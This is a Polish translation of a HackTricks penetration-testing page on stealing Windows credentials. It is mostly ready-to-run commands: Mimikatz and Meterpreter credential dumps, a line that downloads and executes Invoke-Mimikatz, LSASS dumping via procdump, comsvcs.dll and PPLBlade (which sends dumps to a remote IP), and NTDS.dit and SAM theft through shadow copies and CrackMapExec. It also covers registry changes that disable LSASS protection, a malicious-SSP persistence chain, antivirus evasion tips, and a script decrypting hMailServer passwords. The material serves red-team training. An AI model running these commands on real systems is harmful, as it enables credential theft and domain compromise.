# <span class="translation-source-anchor" id="stealing-windows-credentials"></span>Kradzież poświadczeń Windows

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="credentials-mimikatz"></span>Poświadczenia Mimikatz

```bash
#Elevate Privileges to extract the credentials
privilege::debug #This should give am error if you are Admin, butif it does, check if the SeDebugPrivilege was removed from Admins
token::elevate
#Extract from lsass (memory)
sekurlsa::logonpasswords
#Extract from lsass (service)
lsadump::lsa /inject
#Extract from SAM
lsadump::sam
#One liner
mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"
```

**Dowiedz się, co jeszcze potrafi Mimikatz, na** [**tej stronie**](credentials-mimikatz.md).

### Invoke-Mimikatz

```bash
IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds #Dump creds from memory
Invoke-Mimikatz -Command '"privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"'
```

[**Dowiedz się tutaj o niektórych możliwych zabezpieczeniach poświadczeń.**](credentials-protections.md) **Te zabezpieczenia mogą uniemożliwić Mimikatz wyodrębnienie niektórych poświadczeń.**

## <span class="translation-source-anchor" id="credentials-with-meterpreter"></span>Poświadczenia za pomocą Meterpretera

Użyj [**wtyczki Credentials**](https://github.com/carlospolop/MSF-Credentials) **, którą** stworzyłem, aby **wyszukiwać hasła i skróty** na komputerze ofiary.

```bash
#Credentials from SAM
post/windows/gather/smart_hashdump
hashdump

#Using kiwi module
load kiwi
creds_all
kiwi_cmd "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam"

#Using Mimikatz module
load mimikatz
mimikatz_command -f "sekurlsa::logonpasswords"
mimikatz_command -f "lsadump::lsa /inject"
mimikatz_command -f "lsadump::sam"
```

## <span class="translation-source-anchor" id="bypassing-av"></span>Omijanie AV

### Procdump + Mimikatz

Ponieważ **Procdump z** [**SysInternals** ](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)**jest legalnym narzędziem Microsoftu**, Defender go nie wykrywa.\
Za pomocą tego narzędzia możesz **zrzucić proces lsass**, **pobrać zrzut** i **wyodrębnić** z niego **poświadczenia lokalnie** .

Możesz też użyć [SharpDump](https://github.com/GhostPack/SharpDump).

```bash:Dump lsass
#Local
C:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
#Remote, mount https://live.sysinternals.com which contains procdump.exe
net use Z: https://live.sysinternals.com
Z:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
# Get it from webdav
\\live.sysinternals.com\tools\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```c:Extract credentials from the dump
//Load the dump
mimikatz # sekurlsa::minidump lsass.dmp
//Extract credentials
mimikatz # sekurlsa::logonPasswords
```

Ten proces jest wykonywany automatycznie za pomocą [SprayKatz](https://github.com/aas-n/spraykatz): `./spraykatz.py -u H4x0r -p L0c4L4dm1n -t 192.168.1.0/24`

**Uwaga**: Niektóre programy **antywirusowe** mogą **uznać** użycie **procdump.exe do zrzucenia lsass.exe** za **złośliwe** , dzieje się tak, ponieważ **wykrywają** ciągi znaków **„procdump.exe” i „lsass.exe”**. Dlatego **trudniej wykryć** **przekazanie** jako **argumentu** **PID** procesu lsass.exe do programu procdump **zamiast** **nazwy lsass.exe.**

### <span class="translation-source-anchor" id="dumping-lsass-with-comsvcsdll"></span>Zrzucanie lsass za pomocą **comsvcs.dll**

Biblioteka DLL o nazwie **comsvcs.dll** , znajdująca się w `C:\Windows\System32`, odpowiada za **zrzucanie pamięci procesu** w razie awarii. Ta biblioteka DLL zawiera **funkcję** o nazwie **`MiniDumpW`**, którą można wywołać za pomocą `rundll32.exe`.\
Pierwsze dwa argumenty nie mają znaczenia, ale trzeci jest podzielony na trzy elementy. Pierwszym elementem jest identyfikator procesu, który ma zostać zrzutowany; drugim — lokalizacja pliku zrzutu, a trzecim jest dokładnie słowo **full**. Nie ma innych dostępnych opcji.\
Po sparsowaniu tych trzech elementów biblioteka DLL tworzy plik zrzutu i zapisuje w nim pamięć wskazanego procesu.\
Można użyć **comsvcs.dll** do zrzucenia procesu lsass, dzięki czemu nie trzeba przesyłać ani uruchamiać procdump. Ta metoda została szczegółowo opisana pod adresem [https://en.hackndo.com/remote-lsass-dump-passwords/](https://en.hackndo.com/remote-lsass-dump-passwords).<sup>[[9]](#references)</sup>

Do wykonania używa się następującego polecenia:

```bash
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <lsass pid> lsass.dmp full
```

**Możesz zautomatyzować ten proces za pomocą** [**lssasy**](https://github.com/Hackndo/lsassy).

**Wywołanie oparte na numerze porządkowym:** `rundll32.exe` może wywołać ten sam eksport `comsvcs.dll` jako `#+000024`, zamiast podawać nazwę `MiniDump`. W opisywanym przypadku `tasklist` i `find` wskazały PID procesu LSASS. Zmienia to wiersz polecenia, a nie wymagany dostęp do zrzutu pamięci LSASS. Plik wyjściowy nie musi mieć rozszerzenia `.dmp`.<sup>[[19]](#references)</sup>

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll,#+000024 <lsass_pid> C:\Windows\Temp\lsass.dmp full
```

### <span class="translation-source-anchor" id="dumping-lsass-with-task-manager"></span>**Zrzucanie lsass za pomocą Menedżera zadań**

1. Kliknij prawym przyciskiem myszy pasek zadań, a następnie kliknij pozycję Menedżer zadań.
2. Kliknij pozycję Więcej szczegółów.
3. Na karcie Procesy wyszukaj proces „Local Security Authority Process”.
4. Kliknij prawym przyciskiem myszy proces „Local Security Authority Process”, a następnie kliknij pozycję „Utwórz plik zrzutu”.

### <span class="translation-source-anchor" id="dumping-lsass-with-procdump"></span>Zrzucanie lsass za pomocą procdump

[Procdump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) to podpisany przez Microsoft plik binarny będący częścią pakietu [sysinternals](https://docs.microsoft.com/en-us/sysinternals/).

Istniejący zrzut awaryjny całego systemu lub jego skompresowana kopia w dostępnym folderze użytkownika mogą zawierać dane uwierzytelniające do analizy offline. Nazwy plików, takie jak `MEMORY.DMP` i `MEMORY.7z`, są jedynie wskazówkami do sprawdzenia: zweryfikuj pochodzenie i dostęp, nie zakładając, że zawierają użyteczne lub aktualne dane uwierzytelniające.

```
Get-Process -Name LSASS
.\procdump.exe -ma 608 lsass.dmp
```

## <span class="translation-source-anchor" id="offline-credential-extraction-from-vm-snapshots"></span>Pozyskiwanie danych uwierzytelniających offline z migawek maszyn wirtualnych

Czytelna kopia zapasowa maszyny wirtualnej może zawierać zapisaną **kopię pamięci gościa**, nawet bez dostępu do uruchomionego systemu gościa lub LSASS. W przypadku VMware zidentyfikuj metadane migawki `.vmsn` oraz towarzyszący im plik `.vmem`, jeśli występuje; nie myl żadnego z nich z obrazem dysku `.vmdk`. `VMkatz` przetwarza dane wejściowe w postaci migawek lub katalogów maszyn wirtualnych i może odzyskiwać z pamięci gościa [dane uwierzytelniające sesji logowania do systemu Windows](credentials-mimikatz.md), takie jak skróty i bilety. Może także badać dyski wirtualne pod kątem danych SAM/LSA. Warunkiem wstępnym jest dostęp do plików kopii zapasowej, a nie uprawnienia do debugowania działającej maszyny wirtualnej.<sup>[[17]](#references)[[18]](#references)</sup>

```bash
vmkatz snapshot.vmsn
vmkatz --disk disk.vmdk snapshot.vmsn   # Resolve paged-out data when a disk is available
vmkatz /path/to/vm-directory/          # Discover supported VM files
```

W przykładzie z sekcji Checkpoint odzyskano skrót NT **lokalnego** konta Administratora ze zrzutu migawki samodzielnej maszyny wirtualnej. Uwierzytelnienie w domenie powiodło się dopiero po potwierdzeniu odrębnego ponownego użycia hasła; lokalny skrót z kopii zapasowej nie jest z natury poświadczeniem domenowym. Na hoście z ograniczoną ilością pamięci VMkatz może skanować i zwalniać strony pamięci stopniowo, ale skopiowanie migawki na większy host analityczny może być lepszym rozwiązaniem.<sup>[[17]](#references)[[18]](#references)</sup>

## <span class="translation-source-anchor" id="dumpin-lsass-with-pplblade"></span>Zrzucanie lsass za pomocą PPLBlade

[**PPLBlade**](https://github.com/tastypepperoni/PPLBlade) to narzędzie do zrzucania procesów chronionych, które obsługuje zaciemnianie zrzutów pamięci i przesyłanie ich na zdalne stacje robocze bez zapisywania ich na dysku.

**Najważniejsze funkcje**:

1. Omijanie ochrony PPL
2. Zaciemnianie plików zrzutów pamięci w celu uniknięcia mechanizmów wykrywania programu Defender opartych na sygnaturach
3. Przesyłanie zrzutu pamięci metodami RAW i SMB bez zapisywania go na dysku (zrzut bezplikowy)

```bash
PPLBlade.exe --mode dump --name lsass.exe --handle procexp --obfuscate --dumpmode network --network raw --ip 192.168.1.17 --port 1234
```

## <span class="translation-source-anchor" id="lalsdumper--ssp-based-lsass-dumping-without-minidumpwritedump"></span>LalsDumper – zrzucanie LSASS oparte na SSP, bez MiniDumpWriteDump

Ink Dragon dostarcza trzyetapowy program do zrzutów o nazwie **LalsDumper** , który nigdy nie wywołuje `MiniDumpWriteDump`, dzięki czemu haki EDR na tym API nie są uruchamiane:<sup>[[3]](#references)</sup>

1. **Etap 1: program ładujący (`lals.exe`)** – wyszukuje w `fdp.dll` symbol zastępczy składający się z 32 małych liter `d`, zastępuje go bezwzględną ścieżką do `rtu.txt`, zapisuje zmodyfikowaną bibliotekę DLL jako `nfdp.dll` i wywołuje `AddSecurityPackageA("nfdp","fdp")`. Wymusza to załadowanie przez **LSASS** złośliwej biblioteki DLL jako nowego dostawcy obsługi zabezpieczeń (SSP).
2. **Etap 2: działanie wewnątrz LSASS** – gdy LSASS ładuje `nfdp.dll`, biblioteka DLL odczytuje `rtu.txt`, wykonuje XOR każdego bajtu z `0x20` i mapuje zdekodowany blok danych do pamięci, zanim przekaże mu sterowanie.
3. **Etap 3: program do zrzutów** – zmapowany ładunek ponownie implementuje logikę MiniDump, korzystając z **bezpośrednich wywołań systemowych** rozpoznawanych na podstawie skrótów nazw API (`seed = 0xCD7815D6; h ^= (ch + ror32(h,8))`). Dedykowany eksport o nazwie `Tom` otwiera `%TEMP%\<pid>.ddt`, zapisuje skompresowany zrzut LSASS do pliku i zamyka uchwyt, dzięki czemu eksfiltracja może nastąpić później.

Uwagi dla operatorów:

* Umieść `lals.exe`, `fdp.dll`, `nfdp.dll` i `rtu.txt` w tym samym katalogu. Etap 1 zastępuje zakodowany na stałe symbol zastępczy bezwzględną ścieżką do `rtu.txt`, więc rozdzielenie tych plików przerywa cały łańcuch.
* Rejestracja polega na dodaniu `nfdp` do `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages`. Możesz samodzielnie ustawić tę wartość, aby LSASS ponownie ładował SSP przy każdym uruchomieniu.
* Pliki `%TEMP%\*.ddt` zawierają skompresowane zrzuty. Rozpakuj je lokalnie, a następnie przekaż do Mimikatz/Volatility w celu wyodrębnienia poświadczeń.
* Uruchomienie `lals.exe` wymaga uprawnień administratora/SeTcb, aby wywołanie `AddSecurityPackageA` zakończyło się powodzeniem; po jego powrocie LSASS w przejrzysty sposób ładuje nieautoryzowany SSP i wykonuje etap 2.
* Usunięcie biblioteki DLL z dysku nie powoduje jej usunięcia z LSASS. Usuń wpis rejestru i uruchom ponownie LSASS (zrestartuj komputer) albo pozostaw go, aby zapewnić długotrwałą trwałość.

## CrackMapExec

### <span class="translation-source-anchor" id="dump-sam-hashes"></span>Zrzut skrótów SAM

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --sam
```

### <span class="translation-source-anchor" id="dump-lsa-secrets"></span>Zrzut tajemnic LSA

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --lsa
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-from-target-dc"></span>Zrzut pliku NTDS.dit z docelowego kontrolera domeny

```
cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds
#~ cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds vss
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-password-history-from-target-dc"></span>Zrzut historii haseł z pliku NTDS.dit docelowego kontrolera domeny

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-history
```

### <span class="translation-source-anchor" id="show-the-pwdlastset-attribute-for-each-ntdsdit-account"></span>Wyświetlenie atrybutu pwdLastSet dla każdego konta z NTDS.dit

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-pwdLastSet
```

## <span class="translation-source-anchor" id="stealing-sam--system"></span>Wykradanie SAM i SYSTEM

Pliki te powinny znajdować się w **lokalizacjach** _C:\windows\system32\config\SAM_ i _C:\windows\system32\config\SYSTEM._ Jednak **nie można ich po prostu skopiować w zwykły sposób** , ponieważ są chronione.

### <span class="translation-source-anchor" id="from-registry"></span>Z rejestru

Najłatwiej wykraść te pliki, uzyskując ich kopię z rejestru:

```
reg save HKLM\sam sam
reg save HKLM\system system
reg save HKLM\security security
```

**Pobierz** te pliki na maszynę Kali i **wyodrębnij skróty** za pomocą:

```
samdump2 SYSTEM SAM
impacket-secretsdump -sam sam -security security -system system LOCAL
```

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>Kopia woluminu w tle

Za pomocą tej usługi możesz kopiować chronione pliki. Wymagane są uprawnienia administratora.

Informacje o innym sposobie pracy z udostępnionymi w sieci, dostępnymi do odczytu migawkami znajdziesz w sekcji [Poprzednie wersje SMB](../../network-services-pentesting/pentesting-smb/#read-previous-versions-exposed-by-a-share).

#### <span class="translation-source-anchor" id="using-vssadmin"></span>Korzystanie z vssadmin

Plik binarny vssadmin jest dostępny tylko w wersjach Windows Server.

```bash
vssadmin create shadow /for=C:
#Copy SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SAM C:\Extracted\SAM
#Copy SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SYSTEM
#Copy ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\ntds\ntds.dit C:\Extracted\ntds.dit

# You can also create a symlink to the shadow copy and access it
mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

To samo możesz jednak zrobić w **Powershellu**. Oto przykład **kopiowania pliku SAM** (używany dysk to „C:”, a plik jest zapisywany w C:\users\Public), ale możesz w ten sposób kopiować dowolny chroniony plik:

```bash
$service=(Get-Service -name VSS)
if($service.Status -ne "Running"){$notrunning=1;$service.Start()}
$id=(gwmi -list win32_shadowcopy).Create("C:\","ClientAccessible").ShadowID
$volume=(gwmi win32_shadowcopy -filter "ID='$id'")
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\sam" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\system" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\ntds\ntds.dit" C:\Users\Public
$volume.Delete();if($notrunning -eq 1){$service.Stop()}
```

Kod z książki: [https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)<sup>[[7]](#references)</sup>

### Invoke-NinjaCopy

Możesz też użyć [**skryptu PS Invoke-NinjaCopy**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1), aby utworzyć kopię plików SAM, SYSTEM i ntds.dit.

```bash
Invoke-NinjaCopy.ps1 -Path "C:\Windows\System32\config\sam" -LocalDestination "c:\copy_of_local_sam"
```

## <span class="translation-source-anchor" id="active-directory-credentials---ntdsdit"></span>**Dane uwierzytelniające usługi Active Directory — NTDS.dit**

Plik **NTDS.dit** jest uważany za serce **usługi Active Directory** i zawiera kluczowe dane o obiektach użytkowników, grupach oraz ich członkostwie. Przechowywane są w nim **skróty haseł** użytkowników domeny. Ten plik jest bazą danych **Extensible Storage Engine (ESE)** i znajduje się w lokalizacji **_%SystemRoom%/NTDS/ntds.dit_**.

W tej bazie danych przechowywane są trzy główne tabele:

- **Tabela danych**: przechowuje informacje o obiektach, takich jak użytkownicy i grupy.
- **Tabela łączy**: śledzi powiązania, takie jak członkostwo w grupach.
- **Tabela SD**: **deskryptory zabezpieczeń** każdego obiektu są tutaj przechowywane, zapewniając bezpieczeństwo i kontrolę dostępu do przechowywanych obiektów.

Badania Christoffera Anderssona nad warstwą bazy danych szczegółowo opisują te tabele i ich zachowanie zależne od wersji.<sup>[[8]](#references)</sup>

Windows używa biblioteki _Ntdsa.dll_ do interakcji z tym plikiem, a korzysta z niej proces _lsass.exe_. **Część** pliku **NTDS.dit** może znajdować się **w pamięci procesu `lsass`** (prawdopodobnie są tam najnowsze używane dane, co poprawia wydajność dzięki zastosowaniu **pamięci podręcznej**).

#### <span class="translation-source-anchor" id="decrypting-the-hashes-inside-ntdsdit"></span>Odszyfrowywanie skrótów w pliku NTDS.dit

Skrót jest szyfrowany trzykrotnie:

1. Odszyfruj klucz szyfrowania haseł (**PEK**) za pomocą **BOOTKEY** i **RC4**.
2. Odszyfruj **hash** za pomocą **PEK** i **RC4**.
3. Odszyfruj **hash** za pomocą **DES**.

**PEK** ma **taką samą wartość na każdym kontrolerze domeny**, ale jest **zaszyfrowany** w pliku **NTDS.dit** za pomocą specyficznego dla kontrolera domeny **BOOTKEY** z gałęzi **SYSTEM** tego kontrolera domeny. Dlatego do wyodrębnienia poświadczeń potrzebne są zarówno **NTDS.dit** , jak i **SYSTEM** (`C:\Windows\System32\config\SYSTEM`).

Oddzielna [technika przekierowania tablicy uchwytów jądra](../../binary-exploitation/windows-kernel-exploitation/file-handle-table-object-redirection.md) umożliwia skopiowanie już otwartego obiektu pliku NTDS bez użycia VSS, ale wymaga dowolnej możliwości odczytu/zapisu w jądrze kontrolera domeny.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="copying-ntdsdit-using-ntdsutil"></span>Kopiowanie NTDS.dit za pomocą Ntdsutil

Dostępne od systemu Windows Server 2008.

```bash
ntdsutil "ac i ntds" "ifm" "create full c:\copy-ntds" quit quit
```

Możesz również użyć sztuczki z [**kopią w tle woluminu**](#stealing-sam-and-system), aby skopiować plik **ntds.dit** . Pamiętaj, że potrzebna będzie również kopia **pliku SYSTEM** (ponownie: [**zrzuć go z rejestru lub użyj sztuczki z kopią w tle woluminu**](#stealing-sam-and-system)).

### <span class="translation-source-anchor" id="extracting-hashes-from-ntdsdit"></span>**Wyodrębnianie hashy z NTDS.dit**

Po **uzyskaniu** plików **NTDS.dit** i **SYSTEM** możesz użyć narzędzi takich jak _secretsdump.py_ , aby **wyodrębnić hashe**:

```bash
secretsdump.py LOCAL -ntds ntds.dit -system SYSTEM -outputfile credentials.txt
```

Możesz również **wyodrębnić je automatycznie** , używając prawidłowego konta administratora domeny:

```
secretsdump.py -just-dc-ntlm <DOMAIN>/<USER>@<DOMAIN_CONTROLLER>
```

W przypadku **dużych plików NTDS.dit** zaleca się ich wyodrębnianie za pomocą [gosecretsdump](https://github.com/c-sto/gosecretsdump).

Możesz też użyć **modułu Metasploit**: _post/windows/gather/credentials/domain_hashdump_ lub **mimikatz** `lsadump::lsa /inject`

### <span class="translation-source-anchor" id="extracting-domain-objects-from-ntdsdit-to-an-sqlite-database"></span>**Wyodrębnianie obiektów domeny z NTDS.dit do bazy danych SQLite**

Obiekty NTDS można wyodrębnić do bazy danych SQLite za pomocą [ntdsdotsqlite](https://github.com/almandin/ntdsdotsqlite). Wyodrębniane są nie tylko sekrety, ale również całe obiekty wraz z ich atrybutami, co pozwala na dalsze pozyskiwanie informacji z wcześniej pobranego surowego pliku NTDS.dit.

```
ntdsdotsqlite ntds.dit -o ntds.sqlite --system SYSTEM.hive
```

Gałąź `SYSTEM` jest opcjonalna, ale umożliwia odszyfrowanie sekretów (hashy NT i LM oraz dodatkowych poświadczeń, takich jak hasła w postaci jawnego tekstu, klucze Kerberos lub klucze zaufania, a także historia haseł NT i LM). Oprócz innych informacji wyodrębniane są następujące dane: konta użytkowników i komputerów wraz z ich hashami, flagi UAC, znaczniki czasu ostatniego logowania i zmiany hasła, opisy kont, nazwy, UPN, SPN, grupy i członkostwo rekurencyjne, struktura jednostek organizacyjnych i członkostwo w nich, zaufane domeny wraz z typem, kierunkiem i atrybutami relacji zaufania...

## Lazagne

Pobierz plik binarny [tutaj](https://github.com/AlessandroZ/LaZagne/releases). Możesz użyć go do wyodrębniania poświadczeń z różnych programów.

```
lazagne.exe all
```

## <span class="translation-source-anchor" id="other-tools-for-extracting-credentials-from-sam-and-lsass"></span>Inne narzędzia do wyodrębniania poświadczeń z SAM i LSASS

### Windows Credentials Editor (WCE)

To narzędzie umożliwia wyodrębnianie poświadczeń z pamięci. Pobierz je ze strony: [http://www.ampliasecurity.com/research/windows-credentials-editor/](https://www.ampliasecurity.com/research/windows-credentials-editor/)

### fgdump

Wyodrębnianie poświadczeń z pliku SAM

```
You can find this binary inside Kali, just do: locate fgdump.exe
fgdump.exe
```

### PwDump

Wyodrębnianie poświadczeń z pliku SAM

```
You can find this binary inside Kali, just do: locate pwdump.exe
PwDump.exe -o outpwdump -x 127.0.0.1
type outpwdump
```

### PwDump7

Pobierz je ze strony:[ http://www.tarasco.org/security/pwdump_7](http://www.tarasco.org/security/pwdump_7) i po prostu **uruchom** , a hasła zostaną wyodrębnione.

## <span class="translation-source-anchor" id="mining-idle-rdp-sessions-and-weakening-security-controls"></span>Wydobywanie informacji z bezczynnych sesji RDP i osłabianie zabezpieczeń

RAT FinalDraft grupy Ink Dragon zawiera moduł `DumpRDPHistory`, którego techniki przydadzą się każdemu red teamerowi:<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="dumprdphistory-style-telemetry-collection"></span>Zbieranie danych telemetrycznych w stylu DumpRDPHistory

* **Docelowe hosty wychodzących połączeń RDP** – przeanalizuj wszystkie profile użytkowników w `HKU\<SID>\SOFTWARE\Microsoft\Terminal Server Client\Servers\*`. Każdy podklucz zawiera nazwę serwera, `UsernameHint` i znacznik czasu ostatniej modyfikacji. Możesz odtworzyć logikę FinalDraft za pomocą PowerShell:

  ```powershell
  Get-ChildItem HKU:\ | Where-Object { $_.Name -match "S-1-5-21" } | ForEach-Object {
      Get-ChildItem "${_.Name}\SOFTWARE\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue |
        ForEach-Object {
            $server = Split-Path $_.Name -Leaf
            $user = (Get-ItemProperty $_.Name).UsernameHint
            "OUT:$server:$user:$((Get-Item $_.Name).LastWriteTime)"
        }
  }
  ```

* **Ślady przychodzących połączeń RDP** – przeszukaj dziennik `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational` pod kątem identyfikatorów zdarzeń **21** (pomyślne logowanie) i **25** (rozłączenie), aby ustalić, kto administrował tym komputerem:

  ```powershell
  Get-WinEvent -LogName "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational" \
    | Where-Object { $_.Id -in 21,25 } \
    | Select-Object TimeCreated,@{n='User';e={$_.Properties[1].Value}},@{n='IP';e={$_.Properties[2].Value}}
  ```

Gdy już wiesz, który administrator domeny regularnie się łączy, zrzut pamięci procesu LSASS (za pomocą LalsDumper/Mimikatz) wykonaj, gdy jego **rozłączona** sesja nadal istnieje. Mechanizmy CredSSP i awaryjne użycie NTLM pozostawiają w LSASS dane weryfikacyjne i tokeny, które można następnie odtworzyć przez SMB/WinRM, aby pozyskać `NTDS.dit` lub utrwalić dostęp na kontrolerach domeny.

### <span class="translation-source-anchor" id="registry-downgrades-targeted-by-finaldraft"></span>Zmiany rejestru wprowadzane przez FinalDraft w celu obniżenia zabezpieczeń

Ten sam implant modyfikuje także kilka kluczy rejestru, aby ułatwić kradzież poświadczeń:<sup>[[3]](#references)</sup>

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 1 /f
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DSRMAdminLogonBehavior /t REG_DWORD /d 2 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
```

* `DisableRestrictedAdmin=1` wyłącza tryb Restricted Admin dla przychodzących połączeń RDP; **nie** umożliwia przechodzenia z użyciem skrótu za pośrednictwem tego trybu. Ustawienie wartości na `0` umożliwia tryb Restricted Admin na komputerze docelowym, ale klient musi zażądać `/RestrictedAdmin` lub użyć zasad wymagających trybu Restricted Admin.<sup>[[14]](#references)</sup> Sam skrót nie nadaje zdalnych uprawnień administratora; zobacz [wymagania wstępne dotyczące uwierzytelniania RDP](../../network-services-pentesting/pentesting-rdp.md).<sup>[[15]](#references)</sup>
* `LocalAccountTokenFilterPolicy=1` wyłącza filtrowanie tokenów UAC, dzięki czemu lokalni administratorzy otrzymują nieograniczone tokeny przez sieć.
* `DSRMAdminLogonBehavior=2` umożliwia administratorowi DSRM logowanie się, gdy kontroler domeny jest online, dając atakującym dostęp do kolejnego wbudowanego konta o wysokich uprawnieniach.
* `RunAsPPL=0` usuwa zabezpieczenia PPL procesu LSASS, ułatwiając zrzutującym, takim jak LalsDumper, odczyt pamięci.

## <span class="translation-source-anchor" id="hmailserver-configuration-credentials-post-compromise"></span>Poświadczenia konfiguracyjne hMailServer (po przejęciu systemu)

Sprawdź dokładne pliki konfiguracyjne `C:\Program Files\hMailServer\Bin\hMailServer.ini`, `C:\Program Files (x86)\hMailServer\Bin\hMailServer.ini` i `C:\ProgramData\hMailServer\hMailServer.ini` odpowiednio do układu instalacji. Czytelna, niepusta wartość `[Security] AdministratorPassword=` to skrót hasła administratora hMailServer; nie świadczy ona o haśle administratora systemu Windows. Jeśli dane uwierzytelniające zostaną odzyskane, przejęcie konta Windows wymaga niezależnego potwierdzenia ponownego użycia hasła oraz uprawnień do logowania.

W przypadku instalacji korzystających z bazy danych SQL CE osobna wartość `[Database] Password=` w pliku INI chroni bazę danych. W starszych instalacjach ta wartość jest szyfrowana algorytmem Blowfish przy użyciu statycznego klucza `THIS_KEY_IS_NOT_SECRET` i zamiany kolejności bajtów w 4-bajtowych słowach. Użyj ciągu szesnastkowego z pliku INI w tym fragmencie kodu Python:<sup>[[2]](#references)</sup>

Najpierw upewnij się, że bieżące konto może odczytać **zarówno** plik INI, jak i odpowiadającą mu bazę danych SQL CE `.sdf`. Hasło z pliku INI chroni bazę danych; jest odrębne od skrótów haseł kont pocztowych przechowywanych w tej bazie. Badaj lub aktualizuj **kopię** używanej bazy danych — nigdy aktywny plik.

```python
from Crypto.Cipher import Blowfish
import binascii

def swap4(data):
    return b"".join(data[i:i+4][::-1] for i in range(0, len(data), 4))
enc_hex = "HEX_FROM_HMAILSERVER_INI"
enc = binascii.unhexlify(enc_hex)
key = b"THIS_KEY_IS_NOT_SECRET"
plain = swap4(Blowfish.new(key, Blowfish.MODE_ECB).decrypt(swap4(enc))).rstrip(b"\x00")
print(plain.decode())
```

Mając hasło w postaci jawnej, skopiuj bazę SQL CE, aby uniknąć blokady pliku, załaduj dostawcę 32-bitowego i w razie potrzeby zaktualizuj bazę przed wyszukiwaniem skrótów:

```powershell
Copy-Item "C:\Program Files (x86)\hMailServer\Database\hMailServer.sdf" C:\Windows\Temp\
Add-Type -Path "C:\Program Files (x86)\Microsoft SQL Server Compact Edition\v4.0\Desktop\System.Data.SqlServerCe.dll"
$engine = New-Object System.Data.SqlServerCe.SqlCeEngine("Data Source=C:\Windows\Temp\hMailServer.sdf;Password=[DBPASS]")
$engine.Upgrade("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf")
$conn = New-Object System.Data.SqlServerCe.SqlCeConnection("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf;Password=[DBPASS]"); $conn.Open()
$cmd = $conn.CreateCommand(); $cmd.CommandText = "SELECT accountaddress,accountpassword FROM hm_accounts"; $cmd.ExecuteReader()
```

Kolumna `accountpassword` używa formatu skrótów hMailServer (tryb hashcat `1421`). Złamane hasło do skrzynki pocztowej umożliwia przejęcie konta Windows tylko wtedy, gdy to samo hasło jest używane przez konto lokalne lub domenowe, a konto to ma wymagane uprawnienia do zdalnego logowania.

## <span class="translation-source-anchor" id="lsa-logon-callback-interception-lsaaplogonuserex2"></span>Przechwytywanie wywołań zwrotnych logowania LSA (LsaApLogonUserEx2)

Niektóre narzędzia przechwytują **hasła logowania w postaci jawnej** , przechwytując wywołanie zwrotne logowania LSA `LsaApLogonUserEx2`. Pomysł polega na podpięciu lub opakowaniu wywołania zwrotnego pakietu uwierzytelniania, aby przechwycić dane uwierzytelniające **podczas logowania** (przed haszowaniem), a następnie zapisać je na dysku lub przekazać operatorowi. Zwykle realizuje się to za pomocą pomocniczego programu, który wstrzykuje się do LSA lub rejestruje w nim, a następnie zapisuje każde udane logowanie interaktywne lub sieciowe wraz z nazwą użytkownika, domeną i hasłem.<sup>[[1]](#references)</sup>

Uwagi operacyjne:
- Załadowanie programu pomocniczego do ścieżki uwierzytelniania wymaga lokalnych uprawnień administratora lub SYSTEM.
- Przechwycone dane uwierzytelniające pojawiają się tylko podczas logowania (interaktywnego, przez RDP, usługi lub sieć — zależnie od użytego mechanizmu przechwytywania).

## <span class="translation-source-anchor" id="ssms-saved-connection-credentials-sqlstudiobin"></span>Zapisane dane logowania SSMS (sqlstudio.bin)

